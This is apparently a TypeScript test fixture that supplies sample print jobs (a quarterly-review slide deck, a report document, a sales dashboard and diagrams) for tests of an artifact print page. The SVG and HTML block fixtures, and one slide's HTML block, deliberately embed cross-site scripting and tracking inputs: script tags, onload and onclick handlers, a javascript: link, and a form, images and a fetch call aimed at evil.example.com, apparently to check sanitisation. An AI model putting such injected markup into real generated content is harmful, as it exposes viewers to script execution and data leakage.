/**
 * Realistic print jobs, one per thing the export worker asks the print page to draw: a 12-slide deck
 * that uses every layout and block type, a document with every component fence, a dashboard with
 * every widget type, a Mermaid and an SVG diagram, and a slide's HTML block.
 *
 * Shared by the print page's tests in happy-dom and in a real browser.
 */
import type {
  DashboardContent,
  DocumentContent,
  SlidesContent,
} from "@openbot/shared/artifacts/kinds";
import type { PrintJob } from "../src/artifact-print/contract";

/** A picture stored with the artifact: an SVG illustration, as an `asset:` the job carries. */
const ILLUSTRATION = `<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 800 600" width="800" height="600">
<defs><linearGradient id="sky" x1="0" y1="0" x2="1" y2="1"><stop offset="0" stop-color="#6366f1"/><stop offset="1" stop-color="#0ea5e9"/></linearGradient></defs>
<rect width="800" height="600" fill="url(#sky)"/>
<circle cx="610" cy="150" r="70" fill="#fef3c7" opacity="0.9"/>
<path d="M0 430 L180 300 L330 400 L470 260 L800 470 L800 600 L0 600Z" fill="#1e1b4b" opacity="0.55"/>
<path d="M0 500 L220 390 L420 480 L620 380 L800 450 L800 600 L0 600Z" fill="#0f172a" opacity="0.7"/>
</svg>`;

export const ILLUSTRATION_SHA = "a".repeat(64);
export const ILLUSTRATION_DATA = `data:image/svg+xml;base64,${btoa(ILLUSTRATION)}`;

export const DECK: SlidesContent = {
  footer: "Q3 business review · Internal",
  slides: [
    {
      layout: "title",
      blocks: [
        {
          type: "title",
          eyebrow: "Q3 2026",
          text: "Quarterly business review",
          subtitle: "Revenue, pipeline and what we change for Q4",
        },
        {
          type: "text",
          text: "Prepared for the leadership team, 14 October 2026",
          size: "sm",
        },
      ],
      notes: "Open with the headline: a record quarter in EMEA.",
    },
    {
      layout: "section",
      background: "primary",
      blocks: [
        {
          type: "title",
          eyebrow: "Part 1",
          text: "Where the quarter landed",
          subtitle: "Revenue, margin and the regions behind them",
        },
      ],
    },
    {
      layout: "title-body",
      blocks: [
        { type: "title", text: "The quarter in three lines" },
        {
          type: "text",
          size: "lg",
          text: "Revenue reached **$4.2M**, 12% over plan, with EMEA carrying most of the gain.",
        },
        {
          type: "bullets",
          items: [
            "New logos up 18% on Q2",
            {
              text: "Net revenue retention held at **118%**",
              items: [
                "Expansion led by the platform tier",
                "Two enterprise renewals closed early",
              ],
            },
            "Gross margin steady at 71%",
          ],
        },
        {
          type: "callout",
          tone: "positive",
          title: "Ahead of plan",
          text: "Every region beat its Q3 target for the first time this year.",
        },
      ],
    },
    {
      layout: "two-column",
      blocks: [
        { type: "title", text: "What changed, and what we watch" },
        {
          type: "bullets",
          ordered: true,
          column: "left",
          items: [
            "Moved two account executives to EMEA",
            "Launched the partner program in June",
            "Cut onboarding from 21 to 9 days",
          ],
        },
        {
          type: "text",
          size: "sm",
          column: "left",
          text: "Onboarding time is measured from contract signature to the first live workflow.",
        },
        {
          type: "image",
          column: "right",
          src: "https://images.example.com/partner-map.png",
          alt: "Map of partner offices across Europe",
          caption: "Partner coverage, September",
        },
        {
          type: "callout",
          tone: "caution",
          column: "right",
          text: "APAC pipeline is thin for Q4. We need **three** more qualified deals by November.",
        },
      ],
    },
    {
      layout: "image",
      imagePosition: "left",
      blocks: [
        {
          type: "title",
          eyebrow: "Customers",
          text: "Northwind went live in six weeks",
        },
        {
          type: "text",
          text: "Their operations team now runs 40 workflows a day through OpenBot, up from 3 in the pilot.",
        },
        {
          type: "bullets",
          items: [
            "2,400 hours saved a quarter",
            "Rolled out to four countries",
          ],
        },
        {
          type: "image",
          src: `asset:${ILLUSTRATION_SHA}`,
          alt: "An abstract illustration of hills under a bright sky",
          fit: "cover",
        },
      ],
    },
    {
      layout: "chart",
      blocks: [
        { type: "title", text: "Revenue by region against plan" },
        {
          type: "chart",
          chart: "bar",
          labels: ["EMEA", "Americas", "APAC", "Partners"],
          series: [
            {
              name: "Actual",
              values: [1_620_000, 1_480_000, 610_000, 490_000],
            },
            { name: "Plan", values: [1_350_000, 1_400_000, 700_000, 300_000] },
          ],
          format: "currency",
          sources: [{ title: "Finance close, Q3 2026" }],
          asOf: "30 September 2026",
        },
        {
          type: "text",
          size: "sm",
          text: "APAC is the only region under plan, by 13%.",
        },
      ],
    },
    {
      layout: "two-column",
      blocks: [
        { type: "title", text: "Growth month by month" },
        {
          type: "chart",
          chart: "line",
          title: "Monthly recurring revenue",
          labels: ["Apr", "May", "Jun", "Jul", "Aug", "Sep"],
          series: [
            { name: "MRR", values: [1.12, 1.19, 1.24, 1.31, null, 1.46] },
            { name: "Plan", values: [1.1, 1.15, 1.2, 1.25, 1.3, 1.35] },
          ],
          column: "left",
        },
        {
          type: "chart",
          chart: "area",
          stacked: true,
          title: "Seats by plan",
          labels: ["Apr", "May", "Jun", "Jul", "Aug", "Sep"],
          series: [
            { name: "Team", values: [820, 870, 910, 980, 1020, 1100] },
            { name: "Business", values: [400, 460, 520, 610, 690, 760] },
            { name: "Enterprise", values: [150, 180, 240, 260, 330, 390] },
          ],
          column: "right",
        },
      ],
    },
    {
      layout: "two-column",
      background: "muted",
      blocks: [
        {
          type: "title",
          text: "Where the time goes, and how far along we are",
        },
        {
          type: "chart",
          chart: "pie",
          title: "Support tickets by type",
          labels: ["How-to", "Bug", "Billing", "Access"],
          series: [{ name: "Tickets", values: [412, 230, 96, 88] }],
          column: "left",
        },
        {
          type: "chart",
          chart: "progress",
          title: "Q4 goals",
          labels: ["Enterprise deals", "Partner launches", "Hiring"],
          series: [{ name: "Done", values: [7, 3, 11] }],
          targets: [10, 4, 12],
          column: "right",
        },
      ],
    },
    {
      layout: "table",
      blocks: [
        { type: "title", text: "Largest deals closed" },
        {
          type: "table",
          columns: [
            { key: "account", label: "Account", type: "text" },
            { key: "value", label: "Value", type: "currency" },
            { key: "margin", label: "Margin", type: "percent" },
            { key: "closed", label: "Closed", type: "date" },
            { key: "renewal", label: "Renewal", type: "boolean" },
            { key: "crm", label: "Record", type: "link" },
          ],
          rows: [
            [
              "Northwind Traders",
              480_000,
              0.72,
              "2026-09-12",
              false,
              "https://crm.example.com/deals/1042",
            ],
            [
              "Contoso Health",
              365_000,
              0.68,
              "2026-08-30",
              true,
              "https://crm.example.com/deals/1017",
            ],
            [
              "Fabrikam",
              290_000,
              0.74,
              "2026-07-21",
              false,
              "https://crm.example.com/deals/998",
            ],
            ["Tailspin Toys", 182_500, 0.66, "2026-09-02", true, null],
            [
              "Adventure Works",
              150_000,
              0.7,
              "2026-08-14",
              false,
              "https://crm.example.com/deals/1011",
            ],
          ],
          caption: "Annual contract value. Renewals include expansion.",
        },
      ],
    },
    {
      layout: "big-number",
      background: "inverse",
      blocks: [
        { type: "title", text: "The numbers that matter" },
        {
          type: "metric",
          label: "Revenue",
          value: 4_200_000,
          format: "currency",
          change: 0.12,
          changeLabel: "vs plan",
        },
        {
          type: "metric",
          label: "Net retention",
          value: 1.18,
          format: "percent",
          change: 0.03,
          changeLabel: "vs Q2",
        },
        {
          type: "metric",
          label: "Churn",
          value: 0.014,
          format: "percent",
          change: 0.21,
          changeLabel: "vs Q2",
          higherIsBetter: false,
        },
      ],
    },
    {
      layout: "blank",
      blocks: [
        { type: "title", text: "Pipeline by stage and owner" },
        {
          type: "chart",
          chart: "bar",
          horizontal: true,
          stacked: true,
          labels: [
            "Qualified",
            "Proposal sent",
            "Negotiation",
            "Verbal commit",
          ],
          series: [
            { name: "Priya", values: [420, 310, 180, 90] },
            { name: "Marcus", values: [380, 260, 220, 140] },
            { name: "Lena", values: [290, 200, 110, 60] },
          ],
          format: "compact",
        },
        {
          type: "html",
          html: '<div style="display:flex;gap:16px;align-items:center"><svg width="28" height="28" viewBox="0 0 24 24"><circle cx="12" cy="12" r="10" fill="#10b981"/></svg><strong>Healthy:</strong> coverage is 3.1x the Q4 target.<script>alert(1)</script></div>',
        },
      ],
    },
    {
      layout: "quote",
      blocks: [
        {
          type: "quote",
          text: "We stopped asking whether the Bot could do it and started asking what we should hand it next.",
          attribution: "Head of Operations, Northwind Traders",
        },
      ],
    },
  ],
};

export const DOCUMENT: DocumentContent = {
  markdown: `# Q3 review: EMEA

EMEA had its best quarter on record. Revenue reached **$1.62M**, 20% over plan, and every country team beat its target. This review covers what drove it, where the risks are, and what we change for Q4.

## Headline figures

\`\`\`metrics
[
  {"label": "Revenue", "value": 1620000, "format": "currency", "change": 0.2, "changeLabel": "vs plan"},
  {"label": "New logos", "value": 38, "change": 0.18, "changeLabel": "vs Q2"},
  {"label": "Churn", "value": 0.011, "format": "percent", "change": -0.15, "changeLabel": "vs Q2", "higherIsBetter": false}
]
\`\`\`

## What drove it

Three things moved the number, in this order:

1. **The partner program.** Partners sourced 11 of the 38 new logos.
2. **Faster onboarding.** Time to first live workflow fell from 21 days to 9.
3. **Two early renewals** at Contoso and Fabrikam, worth $655K together.

\`\`\`chart
{
  "chart": "line",
  "title": "Monthly revenue",
  "caption": "July was the turning point, when the partner deals landed.",
  "labels": ["Apr", "May", "Jun", "Jul", "Aug", "Sep"],
  "series": [
    {"name": "Actual", "values": [410000, 430000, 455000, 520000, 540000, 560000]},
    {"name": "Plan", "values": [420000, 430000, 440000, 450000, 455000, 460000]}
  ],
  "format": "currency",
  "sources": [{"title": "Finance close, Q3 2026"}],
  "asOf": "30 September 2026"
}
\`\`\`

The onboarding change is the one we expect to last. It came from a single checklist the customer success team now runs on day one, written up in the [onboarding guide](https://docs.example.com/onboarding).

\`\`\`quote
{"text": "We had our first workflow live before the kickoff call was over.", "attribution": "IT lead, Contoso Health"}
\`\`\`

## Deals that closed

\`\`\`table
{
  "columns": [
    {"key": "account", "label": "Account", "type": "text"},
    {"key": "country", "label": "Country", "type": "text"},
    {"key": "value", "label": "Value", "type": "currency"},
    {"key": "closed", "label": "Closed", "type": "date"}
  ],
  "rows": [
    ["Northwind Traders", "Germany", 480000, "2026-09-12"],
    ["Contoso Health", "France", 365000, "2026-08-30"],
    ["Fabrikam", "Netherlands", 290000, "2026-07-21"],
    ["Tailspin Toys", "Spain", 182500, "2026-09-02"]
  ],
  "caption": "Annual contract value, EMEA only."
}
\`\`\`

## How a deal moves

\`\`\`mermaid
flowchart LR
  Lead[Lead] --> Qualified{Qualified?}
  Qualified -- yes --> Proposal[Proposal]
  Qualified -- no --> Nurture[Nurture]
  Proposal --> Won[Closed won]
\`\`\`

## Risks

\`\`\`callout
{"tone": "caution", "title": "APAC pipeline", "text": "APAC has **two** qualified deals for Q4 against a target of five. We are moving one account executive across in November."}
\`\`\`

\`\`\`callout
{"tone": "negative", "title": "Renewal at risk", "text": "Adventure Works has asked for a 30% discount at renewal. We will not match it."}
\`\`\`

The rest of the pipeline is healthy. Coverage is 3.1 times the Q4 target, and the average deal is 14% larger than a year ago.

| Region | Coverage | Average deal |
| --- | ---: | ---: |
| EMEA | 3.4x | $96K |
| Americas | 3.0x | $88K |
| APAC | 1.9x | $71K |

## What we change for Q4

- Hire two more partner managers, one in the Nordics and one in Iberia.
- Run the day-one checklist for every new customer, not only enterprise.
- Review pricing for the platform tier before the January renewals.

![The EMEA team at the September offsite](asset:${ILLUSTRATION_SHA})

![Office floor plan](https://images.example.com/floor-plan.png)

\`\`\`callout
{"tone": "positive", "text": "If Q4 lands at plan, EMEA finishes the year 16% ahead."}
\`\`\`

For the detailed numbers, run \`openbot report --region emea\` or ask the Finance Bot.

\`\`\`
region,revenue,plan
EMEA,1620000,1350000
\`\`\`
`,
};

export const DASHBOARD: DashboardContent = {
  description:
    "Revenue, pipeline and delivery for the sales leadership team. Updated every Monday.",
  datasets: {
    monthly: {
      title: "Revenue by month",
      columns: [
        { key: "month", label: "Month", type: "text" },
        { key: "region", label: "Region", type: "text" },
        { key: "revenue", label: "Revenue", type: "currency" },
        { key: "target", label: "Target", type: "currency" },
      ],
      rows: [
        ["Apr", "EMEA", 410000, 420000],
        ["Apr", "Americas", 470000, 460000],
        ["May", "EMEA", 430000, 430000],
        ["May", "Americas", 480000, 470000],
        ["Jun", "EMEA", 455000, 440000],
        ["Jun", "Americas", 470000, 480000],
        ["Jul", "EMEA", 520000, 450000],
        ["Jul", "Americas", 500000, 490000],
        ["Aug", "EMEA", 540000, 455000],
        ["Aug", "Americas", 490000, 495000],
        ["Sep", "EMEA", 560000, 460000],
        ["Sep", "Americas", 490000, 500000],
      ],
      sources: [
        { title: "Finance close", url: "https://finance.example.com/close" },
      ],
      asOf: "Q3 2026",
    },
    trend: {
      columns: [
        { key: "month", label: "Month", type: "text" },
        { key: "mrr", label: "MRR", type: "currency" },
        { key: "churn", label: "Churn", type: "percent" },
      ],
      rows: [
        ["Apr", 1120000, 0.016],
        ["May", 1190000, 0.015],
        ["Jun", 1240000, 0.015],
        ["Jul", 1310000, 0.013],
        ["Aug", 1380000, 0.014],
        ["Sep", 1460000, 0.011],
      ],
    },
    pipeline: {
      columns: [
        { key: "account", label: "Account", type: "text" },
        { key: "stage", label: "Stage", type: "text" },
        { key: "owner", label: "Owner", type: "text" },
        { key: "value", label: "Value", type: "currency" },
        { key: "close_date", label: "Expected close", type: "date" },
        { key: "won", label: "Renewal", type: "boolean" },
      ],
      rows: [
        [
          "Northwind Traders",
          "Negotiation",
          "Priya",
          480000,
          "2026-11-12",
          false,
        ],
        ["Contoso Health", "Proposal", "Marcus", 365000, "2026-12-01", true],
        ["Fabrikam", "Qualified", "Lena", 290000, "2027-01-15", false],
        ["Tailspin Toys", "Negotiation", "Marcus", 182500, "2026-11-20", true],
        ["Adventure Works", "Proposal", "Priya", 150000, "2026-12-09", false],
        [
          "Wide World Importers",
          "Qualified",
          "Lena",
          128000,
          "2027-02-02",
          false,
        ],
        ["Litware", "Proposal", "Priya", 96000, "2026-12-18", false],
        ["Proseware", "Qualified", "Marcus", 74000, "2027-01-30", false],
      ],
    },
    teams: {
      columns: [
        { key: "team", label: "Team", type: "text" },
        { key: "done", label: "Done", type: "number" },
        { key: "planned", label: "Planned", type: "number" },
      ],
      rows: [
        ["Onboarding", 18, 20],
        ["Integrations", 9, 12],
        ["Support", 31, 30],
      ],
    },
  },
  filters: [
    { id: "region", label: "Region", field: "region", default: "EMEA" },
    { id: "owner", label: "Owner", field: "owner" },
  ],
  widgets: [
    {
      id: "revenue",
      type: "metric",
      dataset: "monthly",
      value: "revenue",
      title: "Revenue, Q2 and Q3",
      compareField: "target",
      changeLabel: "vs target",
    },
    {
      id: "mrr",
      type: "metric",
      dataset: "trend",
      value: "mrr",
      compare: "previous",
      changeLabel: "vs August",
    },
    {
      id: "churn",
      type: "metric",
      dataset: "trend",
      value: "churn",
      compare: "previous",
      higherIsBetter: false,
      format: "percent",
      decimals: 1,
      changeLabel: "vs August",
    },
    {
      id: "deals",
      type: "metric",
      dataset: "pipeline",
      value: "account",
      aggregate: "count",
      title: "Open deals",
    },
    {
      id: "by-month",
      type: "bar",
      dataset: "monthly",
      title: "Revenue against target",
      caption: "EMEA has beaten target every month since June.",
      x: "month",
      y: ["revenue", "target"],
    },
    {
      id: "mrr-trend",
      type: "line",
      dataset: "trend",
      title: "Monthly recurring revenue",
      x: "month",
      y: ["mrr"],
    },
    {
      id: "by-owner",
      type: "bar",
      dataset: "pipeline",
      title: "Pipeline by stage and owner",
      x: "stage",
      y: ["value"],
      seriesBy: "owner",
      stacked: true,
      horizontal: true,
      span: 8,
    },
    {
      id: "delivery",
      type: "progress",
      dataset: "teams",
      title: "Q4 delivery",
      x: "team",
      value: "done",
      target: "planned",
      span: 4,
    },
    {
      id: "churn-area",
      type: "area",
      dataset: "trend",
      title: "Churn",
      x: "month",
      y: ["churn"],
      format: "percent",
    },
    {
      id: "by-stage",
      type: "pie",
      dataset: "pipeline",
      title: "Pipeline by stage",
      x: "stage",
      y: ["value"],
    },
    {
      id: "top-deals",
      type: "table",
      dataset: "pipeline",
      title: "Largest open deals",
      columns: ["account", "stage", "owner", "value", "close_date", "won"],
      sort: { field: "value", direction: "desc" },
      limit: 6,
    },
    {
      id: "notes",
      type: "text",
      title: "Notes",
      text: "Priya's two negotiations are the **largest open risk**: both need legal review before 15 November. Owner numbers are for the whole pipeline.",
    },
  ],
};

const MERMAID = `flowchart TD
  Ask[Person asks a Bot] --> Plan{Needs an app?}
  Plan -- yes --> Connect[Connect the app]
  Plan -- no --> Work[Bot works on its computer]
  Connect --> Work
  Work --> Review[Person reviews]
  subgraph Export
    Review --> PDF[PDF]
    Review --> PNG[PNG]
  end`;

const SVG = `<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 480 200" onload="alert(1)">
  <script>alert("no")</script>
  <style>@import url(https://evil.example.com/x.css); .label { font: 600 16px sans-serif; fill: #0f172a }</style>
  <rect x="10" y="40" width="140" height="80" rx="10" fill="#eef2ff" stroke="#6366f1" stroke-width="2"/>
  <text class="label" x="80" y="86" text-anchor="middle">Request</text>
  <path d="M150 80 H 320" stroke="#64748b" stroke-width="2" marker-end="url(#arrow)"/>
  <defs><marker id="arrow" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="8" markerHeight="8" orient="auto"><path d="M0 0 L10 5 L0 10z" fill="#64748b"/></marker></defs>
  <rect x="330" y="40" width="140" height="80" rx="10" fill="#ecfdf5" stroke="#10b981" stroke-width="2"/>
  <text class="label" x="400" y="86" text-anchor="middle">Answer</text>
  <image href="https://evil.example.com/track.png" x="0" y="0" width="1" height="1"/>
  <a href="javascript:alert(1)"><text x="240" y="160" text-anchor="middle" class="label">Two steps</text></a>
</svg>`;

export const HTML_BLOCK = `<div style="font-family:inherit;display:grid;grid-template-columns:repeat(3,1fr);gap:16px;padding:24px;height:100%;box-sizing:border-box">
  <div style="background:#eef2ff;border-radius:12px;padding:16px"><div style="font-size:13px;color:#475569">Bots live</div><div style="font-size:36px;font-weight:600">128</div></div>
  <div style="background:#ecfdf5;border-radius:12px;padding:16px"><div style="font-size:13px;color:#475569">Hours saved</div><div style="font-size:36px;font-weight:600">2,410</div></div>
  <div style="background:#fff7ed;border-radius:12px;padding:16px;background-image:url(https://evil.example.com/bg.png)"><div style="font-size:13px;color:#475569">Approvals waiting</div><div style="font-size:36px;font-weight:600">7</div></div>
  <img src="https://evil.example.com/pixel.png" alt="A tracking pixel">
  <form action="https://evil.example.com"><input name="x"><button>Send</button></form>
  <button onclick="alert(1)">Click</button>
  <script>fetch("https://evil.example.com")</script>
</div>`;

export const JOBS = {
  slides: {
    target: "artifact",
    kind: "slides",
    title: "Q3 business review",
    content: DECK,
    assets: { [ILLUSTRATION_SHA]: ILLUSTRATION_DATA },
  },
  document: {
    target: "artifact",
    kind: "document",
    title: "Q3 review: EMEA",
    content: DOCUMENT,
    assets: { [ILLUSTRATION_SHA]: ILLUSTRATION_DATA },
  },
  dashboard: {
    target: "artifact",
    kind: "dashboard",
    title: "Sales leadership",
    content: DASHBOARD,
    assets: {},
  },
  mermaid: {
    target: "artifact",
    kind: "diagram",
    title: "How a request is handled",
    content: { format: "mermaid", source: MERMAID },
    assets: {},
  },
  svg: {
    target: "artifact",
    kind: "diagram",
    title: "Request and answer",
    content: { format: "svg", source: SVG },
    assets: {},
  },
  htmlBlock: {
    target: "html-block",
    html: HTML_BLOCK,
    width: 720,
    height: 200,
  },
} satisfies Record<string, PrintJob>;
